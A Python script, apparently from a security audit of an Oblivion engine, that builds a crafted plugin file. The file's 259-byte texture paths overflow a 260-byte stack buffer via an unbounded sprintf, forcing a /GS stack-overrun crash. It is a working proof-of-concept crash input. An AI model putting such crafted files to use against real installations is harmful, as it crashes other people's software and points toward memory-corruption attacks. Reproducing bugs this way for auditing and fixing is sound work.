"""Generate S14EfshOverflow.esp: one EFSH record (01000800) with a 259-byte ICON/ICO2 texture path.

MagicShaderHitEffect::Init (MagicShaderHitEffect.cpp:289,342) and ~MagicShaderHitEffect (:203,209)
call unbounded sprintf(path, "%s\\%s", "Textures", name) into char path[260].
A 259-byte texture name writes 269 bytes -> deterministic /GS 0xC0000409 STATUS_STACK_BUFFER_OVERRUN.

Usage: build_s14_esp.py <Oblivion.esm> <out.esp>
"""
import struct
import sys
import zlib
from pathlib import Path


def rec(rtype: bytes, fid: int, payload: bytes, flags: int = 0) -> bytes:
    return rtype + struct.pack("<IIII", len(payload), flags, fid, 0) + payload


def sub(stype: bytes, payload: bytes) -> bytes:
    return stype + struct.pack("<H", len(payload)) + payload


def grup(label: bytes, gtype: int, content: bytes) -> bytes:
    return b"GRUP" + struct.pack("<I", 20 + len(content)) + label + struct.pack("<iI", gtype, 0) + content


def iter_recs(buf: bytes, start: int, end: int):
    p = start
    while p + 20 <= end:
        rt = buf[p : p + 4]
        rsz = struct.unpack_from("<I", buf, p + 4)[0]
        if rt == b"GRUP":
            yield from iter_recs(buf, p + 20, p + rsz)
            p += rsz
        else:
            flags, fid = struct.unpack_from("<II", buf, p + 8)
            body = buf[p + 20 : p + 20 + rsz]
            if flags & 0x40000:
                body = zlib.decompress(body[4:])
            yield rt, fid, flags, body
            p += 20 + rsz


def iter_subs(body: bytes):
    p = 0
    while p + 6 <= len(body):
        st = body[p : p + 4]
        ssz = struct.unpack_from("<H", body, p + 4)[0]
        yield st, body[p + 6 : p + 6 + ssz]
        p += 6 + ssz


def main() -> None:
    esm_path = Path(sys.argv[1])
    out_path = Path(sys.argv[2])
    esm = esm_path.read_bytes()
    pos = 20 + struct.unpack_from("<I", esm, 4)[0]
    efsh_data = None
    for rt, fid, _flags, body in iter_recs(esm, pos, len(esm)):
        if rt == b"EFSH" and fid == 0x00094CC1:
            for st, sb in iter_subs(body):
                if st == b"DATA":
                    efsh_data = sb
                    break
            break
    if efsh_data is None:
        raise RuntimeError("EFSH 00094CC1 DATA not found in Oblivion.esm")

    # Clear DISABLE_PARTICLE_SHADER (0x08) and DISABLE_TEXTURE_SHADER (0x01) flags in DATA[0..4]
    data_mut = bytearray(efsh_data)
    flags_val = struct.unpack_from("<I", data_mut, 0)[0]
    flags_val &= ~(0x01 | 0x08)
    struct.pack_into("<I", data_mut, 0, flags_val)

    long_tex = (b"A" * 255) + b".dds\0"  # 260 bytes incl NUL; "Textures\\" + 259 + NUL = 269 B > char[260]
    payload = (
        sub(b"EDID", b"S14OverflowEffect\0")
        + sub(b"ICON", long_tex)
        + sub(b"ICO2", long_tex)
        + sub(b"DATA", bytes(data_mut))
    )
    efsh_rec = rec(b"EFSH", 0x01000800, payload)
    efsh_grup = grup(b"EFSH", 0, efsh_rec)
    hedr = sub(b"HEDR", struct.pack("<fiI", 1.0, 1, 0x801))
    tes4 = rec(
        b"TES4",
        0,
        hedr + sub(b"CNAM", b"static_audit\0") + sub(b"MAST", b"Oblivion.esm\0") + sub(b"DATA", struct.pack("<Q", 0)),
    )
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_bytes(tes4 + efsh_grup)
    print(f"wrote {out_path} ({out_path.stat().st_size} bytes)")


if __name__ == "__main__":
    main()
